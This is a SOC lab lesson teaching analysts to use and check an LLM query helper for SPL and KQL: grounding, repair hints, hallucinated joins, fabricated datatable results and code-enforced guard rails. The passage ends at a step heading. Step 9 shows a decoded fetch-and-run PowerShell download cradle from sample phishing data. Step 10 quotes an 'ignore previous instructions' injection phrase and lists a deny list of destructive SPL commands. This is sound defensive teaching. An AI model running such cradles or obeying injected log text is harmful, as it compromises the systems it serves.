# Lesson 13 - AI-assisted SPL and KQL: use it, check it, don't trust it blindly

An AI model can write a first draft of a query or a playbook in seconds. It can also write a query that
runs, returns rows, and answers a different question from the one you asked, or one that makes up its
own data. In this lesson you use the lab's AI query helper and learn the habits that make it safe:
give the model the real schema, check its output on the real data, and review everything before you
trust it.

## What you'll learn

- How to ask the lab's AI helper for SPL and KQL, from PowerShell, in a chat, and in the KQL console
- What the model is shown (the "grounding") and why that matters so much for a small model
- How the helper checks and repairs queries, and why "it ran" does not mean "it is right"
- How to recognise hallucinations and invented data, including the fake `datatable` answer
- Which guard rails are enforced in code, and what prompt injection means for a SOC
- How to review an AI-drafted playbook, and when to use the free local model or a paid one

## Tools

- PowerShell, in the folder `$HOME\soc-lab`, and the lab launcher `.\lab`
- The AI query helper: `.\lab ai "kql: what you want"` (or `spl: ...`) and `.\lab ai chat`
- The KQL console http://localhost:5000/kql (with its **Ask AI** box) and Splunk http://localhost:8000
  (`admin` / `SocLab!2026`, time picker **All time**)
- The local model `qwen2.5-coder:7b`, running free on your GPU in the container `soclab-ollama` (Ollama)
- VS Code, opened from PowerShell with `code <file>`

## Time

1.5-2 hours. Each AI answer takes 10-60 seconds; the very first one of the day takes longer (the model loads).

## Before you start

1. Open **PowerShell** and start the lesson. Every `.\lab` command in this lesson is typed here:

   ```powershell
   cd $HOME\soc-lab
   .\lab lesson start 13
   ```

   `.\lab lesson start 13` starts only the services this lesson needs and stops the others to save
   memory: the free local **AI model** (about 4.7 GB, downloaded the first time; a GPU makes it faster),
   the SOAR web app (for the KQL console), and Splunk and the KQL engine, because the helper checks every
   query it writes on the real data. When it prints **Ready** followed by the URLs, you can continue.

   > **Prefer Claude?** The helper can use Claude instead of the local model (paid, and smarter). Sign in
   > once with `ant auth login`, then create a file named `.env` in the lab folder containing the line
   > `LAB_AI_BACKEND=anthropic` (git ignores `.env`, so it stays private; an `ANTHROPIC_API_KEY=...` line
   > there works instead of signing in). `lesson start 13` then skips the local model. Claude's answers
   > will be worded differently from the examples below, but every step works the same way.

2. Check what is running, in the same PowerShell window:

   ```powershell
   .\lab status
   ```

   You want `soclab-soar`, `soclab-splunk` and `soclab-kusto` with `Up` next to them, plus
   `soclab-ollama` if you use the local model.

> **The helper writes queries; you draw the conclusions.** By default it does **not** show you the
> results, only the query and how many rows it returned. It copies the query to your clipboard so you
> can paste it into the KQL console or Splunk and read the results yourself. Add `--show` to peek at
> the first rows.

## New words

| Word | Meaning |
|---|---|
| **LLM** | Large language model: software that predicts text. Here `qwen2.5-coder:7b` (7 billion parameters, small enough for a laptop GPU). |
| **Prompt** | Everything sent to the model: instructions, context and your question. |
| **Grounding** | Putting real facts into the prompt (table names, columns, sample rows) so the model doesn't guess. |
| **Hallucination** | Output that sounds right but is made up: a column that doesn't exist, SQL inside KQL, invented numbers. |
| **Validation** | Running the generated query on the real engine to see if it works and returns rows. |
| **Repair hint** | A precise message, computed by code, telling the model what went wrong ("this filter leaves 0 events"). |
| **Prompt injection** | Text hidden in data (a log line, an email subject) that tries to give the model new instructions. |
| **Backend** | Which model answers: the free local one (Ollama) or Claude (paid, cloud). |
| **Clipboard** | Windows' copy buffer. Paste with **Ctrl+V**. |

---

### Step 1 - Your first AI query

**The idea.** You describe what you want to look at in plain English; the helper writes the query,
runs it to check that it works, and gives it to you. It chooses **KQL** unless you mention Splunk (or use
`--spl` / `--kql`).

**What we're going to do.** Ask for the password-spray question from lesson 04, read every line of the
answer, then run the query yourself.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai "kql: Which IP addresses tried to sign in to more than 10 different accounts with a wrong password, and how many accounts did each try?" --show
```

Then open http://localhost:5000/kql, click in the query box, press **Ctrl+V** (the helper copied the
query) and click **Run**.

**What you should see.**

```text
[query helper: ollama / qwen2.5-coder:7b]

KQL:

SigninLogs
| where ResultType == "50126"
| summarize AccountCount = dcount(UserPrincipalName), DistinctIPs = dcount(IPAddress) by IPAddress
| where AccountCount > 10
| project IPAddress, AccountCount

This query identifies IP addresses that have attempted to sign in with a wrong password to more than 10 different accounts and shows how many accounts each IP address tried.

Checked: it runs on the lab data and returns 1 row(s). Run it yourself in http://localhost:5000/kql (Logs console) or  .\lab kql '<query>'
   {'IPAddress': '198.51.100.77', 'AccountCount': 36}
(copied to clipboard)
Read it before you trust it: a query can run, return rows and still be wrong.
```

The query you pasted into the KQL console:

```kql
SigninLogs
| where ResultType == "50126"
| summarize AccountCount = dcount(UserPrincipalName), DistinctIPs = dcount(IPAddress) by IPAddress
| where AccountCount > 10
| project IPAddress, AccountCount
```
<!-- expect: 198.51.100.77; 36 -->

The console shows one row: `198.51.100.77`, `36`.

**What just happened.** The first line names the **backend** (local Ollama) and the model. Then comes the
query, one sentence of explanation, and the check: it ran on the lab's data and returned 1 row. Because
you added `--show`, the helper printed that row. In the line `.\lab kql '<query>'`, `<query>` is the
helper's way of saying "your query goes here": never type it literally. The easiest way is the one you
used: paste into the console. Your answer may be worded a little differently, but the first attempt is
deterministic (same question, same model, same answer).

The query looks reasonable, but notice `DistinctIPs = dcount(IPAddress) ... by IPAddress`: counting
distinct IPs per IP is always 1. The model copies patterns without understanding them. Step 3 asks
whether the answer is actually right.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab ai` | The AI query helper. |
| `"kql: Which IP addresses ..."` | Your request in plain English, inside double quotes so PowerShell passes it as one piece. |
| `kql:` | The language you want. **Required every time**: start with `kql:` or `spl:` (the words KQL or SPL anywhere in the request also work). Without it the helper writes nothing and replies *"Which language - SPL or KQL?"*. |
| `--show` | Also print the first result rows (up to 5 rows, 6 columns). Without it you see only the row count. |
| `[query helper: ollama / qwen2.5-coder:7b]` | Which backend and model answered. |
| `Checked: ... returns 1 row(s)` | The helper ran the query read-only on the KQL engine. |
| `(copied to clipboard)` | Paste it with Ctrl+V. |

The KQL console has the same helper built in: on http://localhost:5000/kql, open **Ask AI to write the
KQL**, type your request and click **Generate**. It fills the query box and says
"Checked: it runs on the lab data and returns N row(s). Read it, then press Run".

**How this leads to the next step.** A 7-billion-parameter model has never seen this lab. It still used
the right table, the right column names and the right error code. That is because of what the helper
puts in front of it.

---

### Step 2 - What the model sees

**The idea.** A small model cannot know your schema. It can only copy what you put in front of it.
**Grounding** means sending the real table list, the columns with their types, two real sample rows and a
short briefing about the lab with every request. Sample rows matter most: they show that `ResultType` is
the *string* `"50126"`, not the number 50126, and that device names are lower-case.

**What we're going to do.** Print the exact schema context the helper sent for the spray question, and
read the lab briefing in VS Code.

**Do it.** In PowerShell, in `$HOME\soc-lab` (one line):

```powershell
.\.venv\Scripts\python -c "from ai.schema import kql_context; print(kql_context('Which IP addresses tried to sign in to more than 10 different accounts with a wrong password?'))"
```

Then open the briefing:

```powershell
code ai\context.py
```

**What you should see.** (Long lines shortened with `...`.)

```text
All tables: AlertEvidence, AlertInfo, DeviceEvents, DeviceFileEvents, ..., SigninLogs, Suricata_CL, Syslog, ThreatIntelligenceIndicator, ...
Functions (call like tables): Sysmon (parsed Sysmon events, EventID is int, other columns are strings), SystemEvents (...), _GetWatchlist('HighValueAssets'|'Identities')

TABLE SigninLogs(TimeGenerated:datetime, UserPrincipalName:string, UserDisplayName:string, ..., IPAddress:string, Location:string, LocationDetails:dynamic, ResultType:string, ...)
  sample: TimeGenerated=2026-12-09T05:00:03Z; UserPrincipalName=q.santos@meridianfreight.com; ...; ClientAppUsed=Authenticated SMTP; IPAddress=198.51.100.77; Location=NL; ...; ResultType=50126; ...
  sample: TimeGenerated=2026-12-09T05:00:07.906841Z; UserPrincipalName=n.haddad@meridianfreight.com; ...

Facts: DeviceName values are lower-case FQDNs like 'ws-fin-07.meridian.local'. SigninLogs.ResultType is a string ('0' = success, '50126' = bad password). SecurityEvent.EventID is int. All data is from one day in the past: do not add time filters unless asked.
```

In `ai\context.py` you see the `ROLE` text ("You are the query-writing helper ... Do not run analyses,
guess at findings ...") and the `briefing()` function: the company, every host with its IP and role,
every user and department, where each kind of data lives in KQL and in Splunk, and naming rules
(`WS-FIN-07.meridian.local` in Splunk, `ws-fin-07.meridian.local` in Defender, `GB` not `UK`).

**What just happened.** For every request the helper sends: the **role** (write queries, don't guess
findings), the **briefing** (environment facts, but nothing about the attacks), the **list of all
tables**, the **full column list with types** of the tables your words point to (here `SigninLogs`),
**two sample rows** of each, and a few fixed **facts**. The model saw `ResultType=50126` and
`IPAddress=198.51.100.77` in the samples and copied the right spelling and type. Without them it would
likely guess `ResultType == 50126` (a number: the query would fail) or a column called `IpAddress`.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\.venv\Scripts\python -c "..."` | Runs a short Python program with the lab's Python. No AI is called here. |
| `from ai.schema import kql_context` | The function that builds the KQL part of the prompt. |
| `kql_context('...')` | Picks tables by keywords in your request and prints what the model would receive. |
| `code ai\context.py` | Opens the briefing and the role text in VS Code. |

**How this leads to the next step.** Good grounding gets the syntax right. It does not make the model
think like an analyst. Compare its answer with yours.

---

### Step 3 - Is it right? AI versus you

**The idea.** "Validated" means only that the engine accepted the query and it returned rows. Whether it
answers the **right question** is still your job. In a password spray the most important row is the one
that **worked**.

**What we're going to do.** Write the analyst's version of the spray query and compare.

**Do it.** In the KQL console (http://localhost:5000/kql), run:

```kql
SigninLogs
| summarize Accounts = dcount(UserPrincipalName), Failures = countif(ResultType in ("50126", "50034")), Successes = countif(ResultType == "0") by IPAddress
| where Failures >= 10
```
<!-- expect: 198.51.100.77; 40; 39 -->

**What you should see.**

```text
IPAddress      Accounts  Failures  Successes
198.51.100.77  40        39        1
```

**What just happened.** The AI counted only error **50126** (wrong password) and found **36** accounts. The
spray really touched **40** accounts: 36 wrong passwords, **3 accounts that don't exist** (error 50034) and
**1 success**. That success (a.okafor, over legacy SMTP AUTH; lesson 15 covers it) is the row that turns
"noise" into "account compromise", and the AI's query cannot show it, because it filtered to failures
in its very first line. The question said "wrong password", and the model took it literally. An analyst
asks the next question: did any of it work?

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `summarize ... by IPAddress` | One row per source IP. |
| `Accounts = dcount(UserPrincipalName)` | How many different accounts the IP tried. |
| `Failures = countif(ResultType in ("50126", "50034"))` | Wrong password **or** account doesn't exist. |
| `Successes = countif(ResultType == "0")` | Successful sign-ins (`"0"` is a string here). |
| `where Failures >= 10` | Keep only IPs with many failures: spray-like behaviour. |

**How this leads to the next step.** Here the AI's first attempt ran. Often it doesn't, and the helper
has to repair it. Let's watch a repair.

---

### Step 4 - Watch a repair

**The idea.** When a generated query fails or returns 0 rows, the helper doesn't just say "try again". It
computes a **repair hint** with code: for SPL it adds the search filters one at a time and reports the
first one that leaves 0 events; for KQL it runs the pipeline stage by stage and reports where the rows
disappear. Precise, cheap feedback is what makes a small model usable.

**What we're going to do.** Ask an SSH question in Splunk's language, then reproduce the hint the helper
sent back after its first attempt.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai --spl "Which source IPs had the most failed SSH logins on the Linux server, and which usernames did they try?"
```

The first attempt, in an earlier run of the same question, was this search (it returns 0 events; do not
expect results from it):

```spl norun
index=linux sourcetype=linux_secure process="sshd" action=failure auth_method=password
| stats count AS failures by src, user
| sort - failures
```

Reproduce the hint for it. In PowerShell, in `$HOME\soc-lab` (one line; no AI is called):

```powershell
.\.venv\Scripts\python -c "from ai.assistant import diagnose_empty_spl; print(diagnose_empty_spl('index=linux sourcetype=linux_secure process=sshd action=failure auth_method=password | stats count by src, user'))"
```

Finally run the helper's final search in Splunk (search bar, **All time**):

```spl
index=linux sourcetype=linux_secure process="sshd" action=failure
| stats count AS failed_logins by src, user
| sort - failed_logins
```
<!-- expect: 198.51.100.23; root; 150; deploy; 49 -->

**What you should see.** The helper:

```text
[query helper: ollama / qwen2.5-coder:7b]

SPL:

index=linux sourcetype=linux_secure process="sshd" action=failure
| stats count AS failed_logins by src, user
| sort - failed_logins

This query identifies failed SSH logins on the Linux server and counts the number of failed login attempts per source IP and username. ...

Checked: it runs on the lab data and returns 28 row(s) after 2 tries. Run it yourself in Splunk http://localhost:8000 (time: All time) or  .\lab spl '<query>'
(copied to clipboard)
```

The hint:

```text
Adding the filter auth_method=password to process=sshd action=failure leaves 0 events - that combination never occurs; drop or change it.
```

The Splunk search (first rows):

```text
src            user    failed_logins
198.51.100.23  root    150
198.51.100.23  admin   80
198.51.100.23  ubuntu  60
198.51.100.23  deploy  49
...
```

**What just happened.** `after 2 tries` means the first query was rejected. The model had added
`auth_method=password`, which sounds sensible, but in this data the field `auth_method` is only extracted
from **successful** logins (`Accepted password for deploy ...`), never from failures. The hint, computed
by code and not by the model, named exactly that filter, and the second attempt dropped it. The CLI shows
only the final query; the one-liner lets you see what the model was told.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `--spl` | Answer in SPL. |
| `after 2 tries` | The number of attempts. Each failed attempt is sent back to the model with the engine's error or a hint. |
| `diagnose_empty_spl('...')` | The hint function: takes the base search (before the first `\|`) and adds its filters one by one. |
| `stats count AS failed_logins by src, user` | One row per attacker IP and username tried, with the number of failures. |
| `sort - failed_logins` | Biggest numbers first. |

**How this leads to the next step.** One question, one answer. Real investigations are a conversation:
"now only that IP", "now per account". The chat mode remembers your earlier queries.

---

### Step 5 - Follow-up questions in a chat

**The idea.** In `.\lab ai chat` every new request is sent together with your last few requests and the
queries they produced, so "now only ..." builds on the previous query instead of starting from zero.

**What we're going to do.** Ask for failed sign-ins per IP, then narrow it down with a follow-up.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai chat
```

The prompt changes to `query>`. Type these two lines, pressing Enter after each and waiting for the answer.
Every line must start with the language, `kql:` or `spl:`; a line without one gets the reply
*"Which language - SPL or KQL?"* and no query:

```text
kql: failed sign-ins per IP address
kql: now only the ones from 198.51.100.77, per account
```

Then type `exit` and press Enter. Other things you can type at the `query>` prompt: `new` forgets the
history, `exit` quits.

**What you should see.**

```text
Query helper - say what you want to look at, and say SPL or KQL in EVERY request.
  e.g.  kql: failed sign-ins per user      spl: now add the source IPs
  Follow-ups build on earlier queries. 'new' forgets history, 'exit' quits.

query> kql: failed sign-ins per IP address

KQL:

SigninLogs
| where ResultType != "0"
| summarize FailedAttempts = count(), Users = dcount(UserPrincipalName) by IPAddress
| order by FailedAttempts desc
...
Checked: it runs on the lab data and returns 2 row(s). ...

query> kql: now only the ones from 198.51.100.77, per account

KQL:

SigninLogs
| where ResultType != "0" and IPAddress == "198.51.100.77"
| summarize FailedAttempts = count(), Users = dcount(UserPrincipalName) by UserPrincipalName
| order by FailedAttempts desc
...
Checked: it runs on the lab data and returns 39 row(s). ...
```

Run the first one in the KQL console to see the two IPs:

```kql
SigninLogs
| where ResultType != "0"
| summarize FailedAttempts = count(), Users = dcount(UserPrincipalName) by IPAddress
| order by FailedAttempts desc
```
<!-- expect: 198.51.100.77; 39; 192.0.2.10 -->

```text
IPAddress      FailedAttempts  Users
198.51.100.77  39              39
192.0.2.10     4               4
```

**What just happened.** The second answer kept the table, the failure filter and the column names from
the first, and added `IPAddress == "198.51.100.77"` and `by UserPrincipalName`: the follow-up worked. It
returns 39 rows, one per failed account. Again, review it: `Users = dcount(UserPrincipalName) by
UserPrincipalName` is always 1 (the same copy-without-thinking as in step 1). Harmless, but a sign that
you must read every line. `192.0.2.10` is the office's internet IP: 4 ordinary typos by staff.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab ai chat` | Starts the conversation at the `query>` prompt. |
| `kql: ...` / `spl: ...` | The language for this request. Needed on every line: nothing carries over and nothing is guessed. |
| `new` | Forgets the earlier requests (start a new topic). |
| `exit` | Leaves the chat. |
| `where ResultType != "0"` | Every sign-in that did not succeed. |

**How this leads to the next step.** So far the model stayed inside what it was shown. Questions that
need two tables joined together are where small models start to invent things.

---

### Step 6 - Hallucination hunt

**The idea.** A **hallucination** is confident output that is made up. In queries it shows up as SQL
words inside KQL, columns that don't exist, or a "solution" that quietly answers a different question.
The helper's checks catch syntax errors. They cannot catch a query that runs but means something else.

**What we're going to do.** Ask a question that needs a join between threat intel and network events,
judge the answer, and write the correct query.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai "kql: Which devices connected to domains that are listed in ThreatIntelligenceIndicator, and how many connections each?" --show
```

**What you should see.**

```text
KQL:

DeviceNetworkEvents
| extend NetworkIP = RemoteIP
| join kind=inner ThreatIntelligenceIndicator on $left.NetworkIP == $right.NetworkIP
| summarize Connections = count() by DeviceName, DomainName = extract("DomainName", 1, Description)
| order by Connections desc
...
Checked: it runs on the lab data and returns 1 row(s) after 4 tries. ...
   {'DeviceName': 'ws-fin-07.meridian.local', 'DomainName': '', 'Connections': 867}
```

**What just happened.** It took **4 tries**, and the final query is wrong in two ways:

1. You asked about **domains**; it joined on **IP addresses**. It found the C2 IP, but it can never find a
   listed domain whose IP is not in threat intel (the stager `files.dropzone-share.test` is missing).
2. `extract("DomainName", 1, Description)` is nonsense: it searches the description text for the literal
   word "DomainName". The `DomainName` column in the result is **empty**.

It "validated" because the engine accepted it and it returned a row. In an earlier run the same question
produced SQL inside KQL, which never validated:

```kql norun
DeviceNetworkEvents
| extend DomainName = extract("([a-zA-Z0-9.-]+)", 1, RemoteUrl)
| where DomainName has_any (select DomainName from ThreatIntelligenceIndicator)
| summarize Connections = count() by DeviceName
```

`select ... from ...` is SQL, and `has_any` takes a list, not a sub-query. When the helper gives up after
the last attempt it prints `Could NOT get a working query (...)` instead of pretending: an honest failure
is easier to spot than a confident wrong answer. The correct KQL joins the two tables on the domain:

```kql
ThreatIntelligenceIndicator
| where isnotempty(DomainName)
| join kind=inner (DeviceNetworkEvents | where isnotempty(RemoteUrl)) on $left.DomainName == $right.RemoteUrl
| summarize Connections = count() by DeviceName, DomainName, ThreatType
```
<!-- expect: ws-fin-07.meridian.local; sync.cloudmetrics-api.test; 867; files.dropzone-share.test -->

```text
DeviceName                DomainName                  ThreatType          Connections
ws-fin-07.meridian.local  files.dropzone-share.test   QuillBeacon stager  2
ws-fin-07.meridian.local  sync.cloudmetrics-api.test  QuillBeacon C2      867
```

**The command, piece by piece.** The correct query:

| Piece | What it does |
|---|---|
| `ThreatIntelligenceIndicator \| where isnotempty(DomainName)` | Only the TI entries that are domains. |
| `join kind=inner (DeviceNetworkEvents \| where isnotempty(RemoteUrl))` | Network events that have a domain name. `inner` keeps only matches. |
| `on $left.DomainName == $right.RemoteUrl` | Match when the TI domain equals the connection's domain. `$left` is TI, `$right` the network events. |
| `summarize Connections = count() by DeviceName, DomainName, ThreatType` | One row per device and domain, with the threat name. |

**How this leads to the next step.** A wrong join is subtle. There is a cruder failure that looks even
more convincing: a query that doesn't read your data at all.

---

### Step 7 - Invented data: the fake `datatable`

**The idea.** KQL's `datatable` and `print`, and SPL's `makeresults`, create rows **from values typed into
the query**. They are useful for tests. But an LLM that can't find an answer sometimes writes a query that
types in its own "results". The query runs, returns neat rows, and **every number is invented**.

This really happened in this lab. Asked *"get all tables ordered by row count"*, the web console's AI once
returned a `datatable` with table names and made-up row counts. It looked like this (shortened):

```kql norun
let t = datatable(table_name:string, row_count:int) ["SigninLogs", 700, "DeviceProcessEvents", 1200];
t
| order by row_count desc
```

**What we're going to do.** Ask the same question now, see the guard that blocks invented data, and run the
correct queries in both languages.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai "kql: get all tables ordered by row count" --show
```

Then run the correct KQL in the KQL console:

```kql
union withsource=TableName *
| summarize Rows = count() by TableName
| order by Rows desc
```
<!-- expect: SigninLogs; Zeek_Conn_CL; DeviceProcessEvents -->

And the Splunk equivalent in the Splunk search bar (**All time**):

```spl
| tstats count where index=* by index sourcetype
| sort - count
```
<!-- expect: sysmon; linux_secure; zeek:conn -->

**What you should see.** The helper:

```text
KQL:

union withsource=TableName *
| summarize Rows = count() by TableName
| order by Rows desc

This query counts the number of rows in each table and orders them from the highest to the lowest.

Checked: it runs on the lab data and returns 26 row(s). ...
   {'TableName': 'Suricata_CL', 'Rows': 6756}
   {'TableName': 'Zeek_Conn_CL', 'Rows': 4333}
   ...
```

Splunk (first rows):

```text
index     sourcetype     count
suricata  suricata:eve   7195
zeek      zeek:conn      4333
sysmon    sysmon:json    2864
...
```

**What just happened.** The helper now has two defences. Its instructions say "never invent data ... across
all tables use `union withsource=TableName *`", with a worked example of a row-count question. And code checks
every answer: a query containing `datatable(`, `print` or `range ... from` (KQL) or `makeresults` (SPL) is
**rejected before it runs**, unless your request asked for literal values (words like "decode",
"base64", "test data"). The model gets the message "Your query invents its own data ... Query the real
data" and must try again. If it never stops inventing, you get `Could NOT get a working query (rejected:
the query fabricates its own data ...)` instead of fake numbers.

Your habit as an analyst: if a query's results don't come from a table or index you recognise, don't
believe them. Look for `datatable`, `print` or `makeresults` before you look at the numbers.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `union withsource=TableName *` | Reads **every** table and adds a column `TableName` saying where each row came from. |
| `summarize Rows = count() by TableName` / `order by Rows desc` | Row count per table, biggest first. |
| `\| tstats count where index=* by index sourcetype` | Splunk: counts events from the index metadata, very fast, per index and sourcetype. |
| `sort - count` | Biggest first. |
| `datatable(...) [...]` | Builds a table from typed-in values: the warning sign. |

**How this leads to the next step.** Translating between SPL and KQL is a common AI task in a SOC that
runs both. It has its own traps.

---

### Step 8 - Translate SPL to KQL

**The idea.** SPL and KQL look different but do the same jobs. The traps are in the details:
**wildcards** (`"*\EXCEL.EXE"` in SPL has no direct KQL `==` form) and **field names** (Sysmon's `Image`,
`ParentImage`, `CommandLine`, `Computer` are `FolderPath`, `InitiatingProcessFileName`,
`ProcessCommandLine`, `DeviceName` in Defender, and `DeviceName` is a lower-case FQDN).

**What we're going to do.** Translate the "what did Excel start?" search from lesson 03 and check that both
versions return the same processes.

**Do it.** In PowerShell, in `$HOME\soc-lab` (the SPL goes inside **single** quotes, because it
contains double quotes):

```powershell
.\lab ai translate 'index=sysmon EventID=1 ParentImage="*\\EXCEL.EXE" | stats count by Computer, Image, CommandLine' --to kql --show
```

Run the source search in Splunk (**All time**):

```spl
index=sysmon EventID=1 ParentImage="*\\EXCEL.EXE"
| stats count by Computer, Image, CommandLine
```
<!-- expect: splwow64.exe; cmd.exe /c powershell; WS-FIN-07.meridian.local -->

and the translation in the KQL console:

```kql
DeviceProcessEvents
| where InitiatingProcessFileName endswith "excel.exe"
| summarize Count = count() by DeviceName, FolderPath, ProcessCommandLine
```
<!-- expect: splwow64.exe; cmd.exe /c powershell; ws-fin-07.meridian.local -->

**What you should see.** The helper:

```text
KQL:

DeviceProcessEvents
| where InitiatingProcessFileName endswith "excel.exe"
| summarize Count = count() by DeviceName, FolderPath, ProcessCommandLine
...
Checked: it runs on the lab data and returns 7 row(s). ...
   {'DeviceName': 'ws-fin-02.meridian.local', 'FolderPath': 'C:\\Windows\\splwow64.exe', 'ProcessCommandLine': 'C:\\Windows\\splwow64.exe 12288', 'Count': 4}
   ...
   {'DeviceName': 'ws-fin-07.meridian.local', 'FolderPath': 'C:\\Windows\\System32\\cmd.exe', 'ProcessCommandLine': 'C:\\Windows\\System32\\cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA...', 'Count': 1}
```

Both engines return **7 rows**: `splwow64.exe` (Excel's printing helper, harmless) on six workstations,
and one `cmd.exe /c powershell -nop -w hidden -enc ...` on WS-FIN-07, the phishing macro.

**What just happened.** This time the model avoided both traps: `ParentImage="*\\EXCEL.EXE"` became
`InitiatingProcessFileName endswith "excel.exe"`, and the Sysmon fields became Defender columns. In an
earlier run its first attempt was `InitiatingProcessFileName =~ "*\\EXCEL.EXE"`, which returns 0 rows because
**KQL `==` and `=~` have no wildcards**; the repair hint said exactly that. The rule of thumb: SPL `"*X"`
becomes `endswith "X"`, `"X*"` becomes `startswith "X"`, `"*X*"` becomes `contains "X"` (or `has` for whole words).
(In the Python-style rows printed by `--show`, each `\\` is just how Python displays one backslash.)

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab ai translate '...'` | Translates the query in single quotes. |
| `--to kql` | Target language (the helper also guesses: `index=` means the source is SPL). |
| `ParentImage="*\\EXCEL.EXE"` | SPL: parent path ends in `\EXCEL.EXE`. `\\` is one escaped backslash. |
| `InitiatingProcessFileName endswith "excel.exe"` | KQL: the parent's file name ends with `excel.exe` (`endswith` ignores case). |
| `summarize Count = count() by ...` | The KQL form of `stats count by ...`. |

**How this leads to the next step.** The helper can also explain a query and triage an alert. Those
answers are prose, which is harder to check than a query.

---

### Step 9 - Explain and triage, then mark every claim

**The idea.** `explain` turns a query into plain-language bullets; `triage` gives a first opinion on an
alert. Both are useful for learning and for writing case notes, but prose can contain claims the model
**cannot know** (a time, a parent process, a user). The habit: copy the output into your notes and tag
each sentence **verified** or **not verified** against the data.

**What we're going to do.** Explain the KQL of a Sigma rule from lesson 09, triage one alert, and tag the
claims.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai explain "DeviceProcessEvents | where InitiatingProcessFileName in~ ('excel.exe', 'winword.exe', 'outlook.exe') | where FileName in~ ('cmd.exe', 'powershell.exe', 'wscript.exe', 'mshta.exe')"
.\lab ai triage "Office Application Spawning a Shell or Script Host on WS-FIN-07: EXCEL.EXE started cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA..."
```

Then verify the triage's claims yourself. For example, the process chain and the decoded command, in the
KQL console:

```kql
DeviceProcessEvents
| where DeviceName startswith "ws-fin-07" and InitiatingProcessFileName =~ "excel.exe" and ProcessCommandLine has "-enc"
| extend Encoded = extract(@"-enc\s+(\S+)", 1, ProcessCommandLine)
| extend Decoded = replace_string(base64_decode_tostring(Encoded), "\u0000", "")
| project Timestamp, FileName, Decoded
```
<!-- expect: cmd.exe; files.dropzone-share.test/a.ps1 -->

**What you should see.** The two AI answers are free text and differ from run to run, so they are not
printed here. They follow the structure the helper asks for:

- `explain`: one bullet per pipe stage, then what a hit would mean for an analyst, then one way the query
  could produce false positives.
- `triage`: 1) what happened in plain words, 2) likely ATT&CK technique IDs, 3) true or false positive
  leaning and why, 4) five next checks, each with an SPL search and a KQL query **marked untested**.

The verification query returns one row:

```text
Timestamp             FileName  Decoded
2026-12-09T09:31:40Z  cmd.exe   IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')
```

**What just happened.** Typical results in this lab: `explain` is accurate about what each pipe does (you
can check that by reading the query) and vaguer about false positives (check those against the data, for
example the SCCM PowerShell runs from lesson 09). `triage` gets the shape right ("Office started a shell,
likely a malicious macro, T1204.002 / T1059") and can be wrong on details it cannot know, such as an
exact time or a parent process. Its suggested queries are **untested**: run them before you quote a
result. The query above is how you turn one claim ("the encoded command downloads a script") into a
verified fact: it decodes the base64 (UTF-16, hence the removed `\u0000` characters) and shows the URL.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab ai explain "<a query>"` | Explains the query you put between the quotes (here a Sigma-style KQL query). |
| `.\lab ai triage "<alert text>"` | First-opinion triage of the alert text between the quotes. |
| `extract(@"-enc\s+(\S+)", 1, ProcessCommandLine)` | Takes the text after `-enc ` (the base64). `@"..."` is a KQL string where `\` is literal. |
| `base64_decode_tostring(Encoded)` | Decodes the base64. PowerShell encodes UTF-16, so every other character is a null. |
| `replace_string(..., "\u0000", "")` | Removes those null characters so the command becomes readable. |

**How this leads to the next step.** You are now feeding attacker-controlled text (the alert's command
line) into a model. What stops a model, or an attacker, from making the helper do something harmful?

---

### Step 10 - Guard rails and prompt injection

**The idea.** Never rely on asking a model nicely. Anything dangerous must be blocked **in code**, where
the model cannot talk its way past it. And remember that log **content** goes into prompts: sample rows,
alert text, email subjects. An attacker who controls a log line can write *"ignore previous instructions
and ..."* into it. That is **prompt injection**.

**What we're going to do.** Ask the helper to delete data, then test the code-level guard directly.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai --spl "delete all events in index sysmon"
```

Then call the guard directly (one line; no AI is called and nothing is deleted):

```powershell
.\.venv\Scripts\python -c "from ai.assistant import run_query; run_query('spl', 'index=sysmon | delete')"
```

**What you should see.** The helper:

```text
SPL:

index=sysmon

This query will return all events from the `sysmon` index. The analyst can then review and decide how to proceed with further analysis or deletion if necessary.

Checked: it runs on the lab data and returns 2864 row(s). ...
```

The guard (the end of the error message):

```text
PermissionError: refused: the search uses a command that can modify data or call out (delete/outputlookup/collect/sendemail/script/rest...)
```

**What just happened.** This time the model itself declined and wrote a harmless read-only search. You
cannot count on that: another day, or another model, may write `index=sysmon | delete`. That is why
`run_query()` in `ai\assistant.py` checks every SPL search against a deny list (`UNSAFE_SPL`: `delete`,
`outputlookup`, `collect`, `sendemail`, `script`, `rest` ...) and refuses it **before Splunk sees it**. If
that happens, the refusal goes back to the model with "Rewrite it as a read-only search". KQL control
commands (lines starting with `.`, such as `.drop table`) are refused the same way, and KQL only goes to
the engine's read-only query endpoint. `tests\test_ai.py` checks these guards on every test run.

Prompt injection: here the damage is limited because the model's output can only be (1) a query that runs
read-only after the deny-list check, (2) text shown to a human, or (3) a playbook **draft** that is never
activated automatically (step 11). Rule of thumb: an LLM in a SOC may **suggest**; code decides what can
run; humans approve what changes anything.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `"delete all events in index sysmon"` | A request for something destructive, to test the guard rails. |
| `run_query('spl', '...')` | The function every generated query goes through before it reaches an engine. |
| `index=sysmon \| delete` | The search that must never run (`delete` removes events in Splunk). |
| `PermissionError: refused: ...` | The code-level refusal. The Python traceback above it is normal. |

**How this leads to the next step.** Queries are read-only. Playbooks are not: they block, isolate and
disable. So an AI-drafted playbook needs the strictest review.

---

### Step 11 - Draft a playbook, then review it like code

